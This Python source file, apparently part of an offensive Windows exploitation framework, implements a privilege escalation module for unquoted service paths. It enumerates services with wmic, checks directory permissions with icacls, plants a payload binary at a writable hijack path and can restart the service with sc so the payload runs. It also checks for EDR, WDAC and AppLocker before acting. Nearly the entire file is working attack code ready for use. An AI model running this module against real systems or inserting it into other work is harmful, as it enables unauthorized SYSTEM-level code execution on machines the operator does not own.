"""
winxploit.modules.escalation.service.unquoted_path - Unquoted Service Path Exploitation
========================================================================================

Exploits the Windows service path resolution behaviour when a service
executable path contains spaces and is not enclosed in quotes.  Windows
tries to resolve the path by appending ``.exe`` at each space boundary
from left to right, which allows an attacker to plant a malicious binary
at one of the intermediate path locations.

Example: ``C:\\Program Files\\Vendor App\\service.exe`` resolves as:
  1. ``C:\\Program.exe``
  2. ``C:\\Program Files\\Vendor.exe``
  3. ``C:\\Program Files\\Vendor App\\service.exe``

If the attacker can write to any of the intermediate directories, they
can plant a binary that executes as the service account.

MITRE ATT&CK: T1574.009 (Hijack Execution Flow: Path Interception by Unquoted Path)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_applocker_status,
    check_edr_presence,
    check_wdac_status,
)

logger = logging.getLogger(__name__)


class UnquotedServicePath(BaseModule):
    """Exploit unquoted service paths by planting a malicious binary at a
    writable intermediate path location.

    The attack flow:
    1. Enumerate services with unquoted paths that contain spaces.
    2. For each candidate, compute the intermediate hijack paths.
    3. Check write permissions on each intermediate directory with ``icacls``.
    4. Plant the payload binary at the first writable location.
    5. Optionally trigger a service restart to execute the payload.
    6. Cleanup removes the planted binary.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/service/unquoted_path"
    description = (
        "Exploit unquoted service paths by planting a binary at a writable "
        "intermediate path location"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/009/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#unquoted-service-paths",
        "https://medium.com/@SumitVerma101/windows-privilege-escalation-part-1-unquoted-service-path-c7a011a8d8ae",
    ]
    mitre_attack = ["T1574.009"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "File created at intermediate path location",
        "Service restart (EventID 7036) if TRIGGER_RESTART is true",
        "Process creation (icacls, sc)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _planted_path: str = ""
    _target_service: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Local path to payload binary to upload",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a vulnerable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="TRIGGER_RESTART",
            description="Attempt to restart the service to trigger payload execution",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services with exploitable unquoted paths."""
        try:
            service_name = self.get_option("SERVICE_NAME")

            if service_name:
                binpath = await self._get_service_raw_binpath(session, service_name)
                if not binpath:
                    return CheckResult.not_vulnerable(
                        details=f"Could not retrieve binary path for '{service_name}'"
                    )

                hijack_candidates = self._compute_hijack_paths(binpath)
                if not hijack_candidates:
                    return CheckResult.not_vulnerable(
                        details=(
                            f"Service '{service_name}' does not have an "
                            "exploitable unquoted path"
                        )
                    )

                writable = await self._find_writable_hijack_path(
                    session, hijack_candidates
                )
                if writable:
                    return CheckResult.likely_vulnerable(
                        confidence=0.95,
                        details=(
                            f"Service '{service_name}' has unquoted path "
                            f"'{binpath}'; writable hijack location: "
                            f"{writable['hijack_path']}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=(
                        f"Service '{service_name}' has unquoted path but no "
                        "writable hijack locations"
                    )
                )

            # Auto-discover
            vulnerable = await self._find_vulnerable_services(session)
            if vulnerable:
                summaries = [
                    f"{v['service_name']} -> {v['hijack_path']}"
                    for v in vulnerable[:5]
                ]
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Found {len(vulnerable)} exploitable unquoted path(s): "
                        f"{'; '.join(summaries)}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No exploitable unquoted service paths found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the unquoted service path exploitation."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            service_name = self.get_option("SERVICE_NAME")
            payload_path = self.get_option("PAYLOAD_PATH")
            auto_select = self.get_option("AUTO_SELECT")
            trigger_restart = self.get_option("TRIGGER_RESTART")

            # -- Resolve target --------------------------------------------------
            hijack_target: dict[str, Any] | None = None

            if service_name:
                binpath = await self._get_service_raw_binpath(session, service_name)
                if not binpath:
                    return ModuleResult.failure(
                        error=f"Could not retrieve binary path for '{service_name}'"
                    )
                candidates = self._compute_hijack_paths(binpath)
                if not candidates:
                    return ModuleResult.failure(
                        error=(
                            f"Service '{service_name}' path is quoted or "
                            "does not contain spaces"
                        ),
                    )
                writable = await self._find_writable_hijack_path(session, candidates)
                if writable:
                    hijack_target = {
                        "service_name": service_name,
                        "binary_path": binpath,
                        **writable,
                    }

            elif auto_select:
                output_lines.append("[*] Auto-selecting vulnerable service...")
                vulnerable = await self._find_vulnerable_services(session)
                if vulnerable:
                    hijack_target = vulnerable[0]
                    service_name = hijack_target["service_name"]
                    output_lines.append(
                        f"[+] Selected: {service_name} -> "
                        f"{hijack_target['hijack_path']}"
                    )

            if not hijack_target:
                return ModuleResult.failure(
                    error="No exploitable unquoted service path found",
                    output="\n".join(output_lines),
                )

            if not service_name:
                service_name = hijack_target["service_name"]

            self._target_service = service_name
            hijack_path = hijack_target["hijack_path"]
            self._planted_path = hijack_path

            output_lines.append(
                f"[*] Service: {service_name}"
            )
            output_lines.append(
                f"[*] Original path: {hijack_target.get('binary_path', 'N/A')}"
            )
            output_lines.append(
                f"[*] Hijack location: {hijack_path}"
            )
            output_lines.append(
                f"[*] Writable directory: {hijack_target.get('writable_dir', 'N/A')}"
            )

            # -- Plant the payload -----------------------------------------------
            if payload_path:
                output_lines.append(f"[*] Uploading payload from: {payload_path}")
                upload_success = await session.upload(payload_path, hijack_path)
                if not upload_success:
                    return ModuleResult.failure(
                        error="Failed to upload payload to hijack location",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Payload uploaded successfully")
            else:
                # Create a minimal command wrapper
                output_lines.append(
                    "[*] No PAYLOAD_PATH set; creating a placeholder marker file"
                )
                # In a real engagement, you would upload a compiled binary.
                # Here we create a marker to demonstrate the vulnerability.
                marker_cmd = (
                    f'cmd.exe /c "echo WINXPLOIT_MARKER > "{hijack_path}""'
                )
                mk_result = await self._exec(session, marker_cmd)
                if mk_result[2] != 0:
                    return ModuleResult.failure(
                        error=(
                            f"Failed to plant file at {hijack_path}: "
                            f"{mk_result[1] or mk_result[0]}"
                        ),
                        output="\n".join(output_lines),
                    )
                output_lines.append(f"[+] Marker file planted at: {hijack_path}")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=hijack_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f "{hijack_path}"',
                    description=(
                        f"Planted binary at unquoted path hijack location "
                        f"for service '{service_name}'"
                    ),
                )
            )

            # -- Optionally trigger restart --------------------------------------
            if trigger_restart:
                output_lines.append(f"[*] Triggering restart of '{service_name}'...")

                stop_result = await self._exec(
                    session, f'sc stop "{service_name}"'
                )
                if stop_result[2] != 0:
                    output_lines.append(
                        f"[!] Stop returned code {stop_result[2]}: "
                        f"{stop_result[0].strip()}"
                    )

                await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

                start_result = await self._exec(
                    session, f'sc start "{service_name}"'
                )
                if start_result[2] != 0:
                    output_lines.append(
                        f"[!] Start returned code {start_result[2]}: "
                        f"{start_result[0].strip()}"
                    )
                else:
                    output_lines.append("[+] Service restarted; payload should execute")
            else:
                output_lines.append(
                    "[*] TRIGGER_RESTART is disabled; payload will execute on "
                    "next service restart or system reboot"
                )

            output_lines.append("[+] Unquoted path exploitation complete")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Unquoted path exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "hijack_path": self._planted_path,
                "trigger_restart": trigger_restart,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.009"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the planted binary from the hijack location."""
        if not self._planted_path:
            return False

        try:
            result = await self._exec(
                session, f'del /f "{self._planted_path}"'
            )
            return result[2] == 0
        except Exception:
            return False

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, WDAC, and AppLocker before exploitation."""
        warnings: list[str] = []

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)} — "
                    "planted binaries may be quarantined or flagged"
                )
        except Exception as exc:
            logger.debug("EDR pre-flight check failed: %s", exc)

        try:
            wdac_enforced = await check_wdac_status(session)
            if wdac_enforced:
                warnings.append(
                    "WDAC is enforcing — unsigned planted binaries will "
                    "likely be blocked from executing"
                )
        except Exception as exc:
            logger.debug("WDAC pre-flight check failed: %s", exc)

        try:
            applocker_enabled, applocker_rules = await check_applocker_status(
                session
            )
            if applocker_enabled:
                exe_rules = applocker_rules.get("Exe", 0)
                warnings.append(
                    f"AppLocker is enforcing ({exe_rules} Exe rules) — "
                    "planted binaries may be blocked by policy"
                )
        except Exception as exc:
            logger.debug("AppLocker pre-flight check failed: %s", exc)

        return warnings

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_service_raw_binpath(
        self, session: Any, service_name: str
    ) -> str:
        """Get the raw (unprocessed) binary path for a service.

        Uses locale-aware matching for the BINARY_PATH_NAME field, which
        varies across Windows display languages (e.g. ``BINÄR_PFADNAME``
        in German, ``NOM_CHEMIN_BINAIRE`` in French).
        """
        stdout, _, rc = await self._exec(session, f'sc qc "{service_name}"')
        if rc != 0 or not stdout:
            return ""

        # Locale-aware binary path field keywords (uppercase for comparison).
        _BINPATH_KEYWORDS = (
            "BINARY_PATH_NAME",   # English
            "BINÄR_PFADNAME",     # German
            "NOM_CHEMIN_BINAIRE", # French
            "NOMBRE_RUTA_BINARIO",# Spanish
            "BINARY",             # Fallback partial match
        )

        for line in stdout.splitlines():
            stripped = line.strip()
            if not stripped or ":" not in stripped:
                continue
            field_name = stripped.split(":", 1)[0].strip().upper()
            if any(kw in field_name for kw in _BINPATH_KEYWORDS):
                return stripped.split(":", 1)[1].strip()
        return ""

    @staticmethod
    def _compute_hijack_paths(binary_path: str) -> list[dict[str, str]]:
        """Compute ALL intermediate hijack paths for an unquoted service path.

        Windows resolves unquoted paths by walking the full path string
        character by character.  At each space boundary it tries appending
        ``.exe`` to the left-hand portion.  For example::

            C:\\Program Files\\Vendor App\\Sub Dir\\svc.exe

        generates candidates (in order):
            C:\\Program.exe
            C:\\Program Files\\Vendor.exe
            C:\\Program Files\\Vendor App\\Sub.exe

        This method faithfully reproduces that algorithm by scanning the
        *full* executable path for space characters and producing a
        candidate at every one.

        Args:
            binary_path: The raw binary path from the service configuration.

        Returns:
            A list of dicts with ``hijack_path`` and ``parent_dir`` keys.
            Empty if the path is quoted or has no spaces.
        """
        path = binary_path.strip()

        # Not exploitable if already quoted
        if path.startswith('"'):
            return []

        # Extract the executable portion (before arguments)
        exe_match = re.match(r"^(.*?\.\w{2,3})(?:\s|$)", path, re.IGNORECASE)
        exe_path = exe_match.group(1) if exe_match else path

        # Must contain spaces to be exploitable
        if " " not in exe_path:
            return []

        # NOTE: We intentionally do NOT skip system32 or any other paths
        # here.  The actual exploitability is determined by the icacls
        # writability check in _find_writable_hijack_path().  Blanket
        # path-prefix exclusions cause false negatives.

        candidates: list[dict[str, str]] = []
        seen: set[str] = set()

        # Walk the exe_path character by character.  At every space,
        # generate a hijack candidate: everything to the left + ".exe".
        for i, ch in enumerate(exe_path):
            if ch != " ":
                continue

            left = exe_path[:i]
            # The candidate must be at least "X:\Y" (drive + something)
            if len(left) < 4:
                continue

            hijack_path = left + ".exe"

            # Avoid duplicates (multiple spaces in same segment)
            if hijack_path.lower() in seen:
                continue
            seen.add(hijack_path.lower())

            # Parent directory is everything before the last backslash
            last_sep = left.rfind("\\")
            parent_dir = left[:last_sep] if last_sep > 0 else left

            candidates.append({
                "hijack_path": hijack_path,
                "parent_dir": parent_dir,
            })

        return candidates

    async def _find_writable_hijack_path(
        self, session: Any, candidates: list[dict[str, str]]
    ) -> dict[str, Any] | None:
        """Check each candidate hijack path's parent directory for write access.

        Returns the first writable candidate or ``None``.
        """
        for candidate in candidates:
            parent_dir = candidate["parent_dir"]
            stdout, _, rc = await self._exec(
                session, f'icacls "{parent_dir}"'
            )
            if rc != 0 or not stdout:
                continue

            if self._directory_is_writable(stdout):
                return {
                    "hijack_path": candidate["hijack_path"],
                    "writable_dir": parent_dir,
                }
        return None

    @staticmethod
    def _directory_is_writable(icacls_output: str) -> bool:
        """Determine if ``icacls`` output indicates a directory is writable
        by non-admin principals."""
        safe_principals = {
            "nt authority\\system",
            "builtin\\administrators",
            "nt service\\trustedinstaller",
        }
        write_perms = {"(F)", "(M)", "(W)", "(WD)", "(AD)", "(WA)"}

        for line in icacls_output.splitlines():
            line = line.strip()
            if not line or "Successfully" in line:
                continue

            match = re.match(r"^\s*([^:]+):(.*)", line)
            if not match:
                continue

            principal = match.group(1).strip()
            perm_str = match.group(2).strip()

            if principal.lower() in safe_principals:
                continue

            if any(perm in perm_str for perm in write_perms):
                return True

        return False

    async def _find_vulnerable_services(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Enumerate all services and find those with exploitable unquoted paths
        and writable hijack directories.

        Returns a list of dicts with ``service_name``, ``binary_path``,
        ``hijack_path``, and ``writable_dir`` keys.
        """
        vulnerable: list[dict[str, Any]] = []

        # Enumerate services
        stdout, _, rc = await self._exec(
            session,
            "wmic service get Name,PathName,StartMode,StartName /format:csv",
        )
        if rc != 0 or not stdout:
            return vulnerable

        lines = stdout.strip().splitlines()
        header_idx: int | None = None
        for i, line in enumerate(lines):
            if "Name" in line and "PathName" in line:
                header_idx = i
                break

        if header_idx is None:
            return vulnerable

        headers = [h.strip() for h in lines[header_idx].split(",")]

        for line in lines[header_idx + 1:]:
            line = line.strip()
            if not line:
                continue

            fields = line.split(",")
            if len(fields) < len(headers):
                continue
            if len(fields) > len(headers):
                fields = fields[len(fields) - len(headers):]

            svc: dict[str, str] = {}
            for header, value in zip(headers, fields):
                h = header.strip()
                v = value.strip()
                if h == "Name":
                    svc["name"] = v
                elif h == "PathName":
                    svc["path"] = v
                elif h == "StartMode":
                    svc["start_mode"] = v
                elif h == "StartName":
                    svc["account"] = v

            svc_name = svc.get("name", "")
            raw_path = svc.get("path", "")
            if not svc_name or not raw_path:
                continue

            candidates = self._compute_hijack_paths(raw_path)
            if not candidates:
                continue

            writable = await self._find_writable_hijack_path(session, candidates)
            if writable:
                vulnerable.append({
                    "service_name": svc_name,
                    "binary_path": raw_path,
                    "start_mode": svc.get("start_mode", ""),
                    "account": svc.get("account", ""),
                    **writable,
                })

        return vulnerable
